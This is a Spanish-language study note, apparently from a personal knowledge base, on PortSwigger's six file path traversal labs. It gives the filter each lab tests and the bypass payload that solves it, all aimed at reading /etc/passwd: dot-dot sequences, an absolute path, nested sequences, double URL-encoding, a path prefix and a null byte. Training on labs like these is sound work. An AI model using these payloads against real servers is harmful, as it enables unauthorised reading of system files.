---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/file-path-traversal"
formato: curso
leido: 
aliases:
  - PortSwigger path traversal
tags:
  - dominio/web
---

# @portswigger-path-traversal-labs

## De qué va

Academy de PortSwigger, módulo **File path traversal**. Seis labs, uno por capa de filtro de ruta. El módulo de subida va aparte en [[@portswigger-file-upload-labs]]. Ejes en [[Path traversal]] y [[MOC - File inclusion]].

## Progresión del módulo

Sin filtro → se bloquean secuencias (ruta absoluta) → se quitan secuencias no recursivamente → URL-decode superfluo (doble codificación) → se valida el inicio de la ruta → se valida la extensión (null byte).

## Labs

### Simple case

> [!example]- Solución
> **Aísla:** sin filtro → [[Path traversal]]
> `?filename=../../../etc/passwd` en el parámetro de imagen.

^simple

### Traversal sequences blocked with absolute path bypass

> [!example]- Solución
> **Aísla:** [[Path traversal]]
> Filtra `../` pero acepta ruta absoluta: `?filename=/etc/passwd`.

^ruta-absoluta

### Traversal sequences stripped non-recursively

> [!example]- Solución
> **Aísla:** stripping no recursivo
> Quita `../` una vez. Anidar: `....//....//....//etc/passwd` → tras quitar el `../` del medio queda `../`.

^stripping-no-recursivo

### Superfluous URL-decode

> [!example]- Solución
> **Aísla:** doble URL-encoding
> El filtro decodifica una vez y la app otra. `..%252f..%252f..%252fetc/passwd` (`%252f` → `%2f` → `/`).

^doble-encode

### Validation of start of path

> [!example]- Solución
> **Aísla:** validación del prefijo
> Exige que empiece por la carpeta base. `/var/www/images/../../../etc/passwd`.

^inicio-de-ruta

### Validation of file extension with null byte bypass

> [!example]- Solución
> **Aísla:** null byte
> Exige terminar en `.png`. `../../../etc/passwd%00.png` → el null byte trunca antes de la extensión.

^null-byte

## Qué me llevo

- [x] Destilar → [[Path traversal]]
- [x] Destilar → [[LFI - inclusión local]]
- [x] Destilar → [[LFI - de lectura a RCE]]
- [ ] Validar en lab los seis bypass (`probado:` → fecha, `contexto: portswigger-academy`)

## Notas

PortSwigger cubre traversal a fondo; wrappers PHP y LFI→RCE son más de HackTricks / labs propios. Las matrices combinan ambas fuentes; los payloads no se copian enteros.
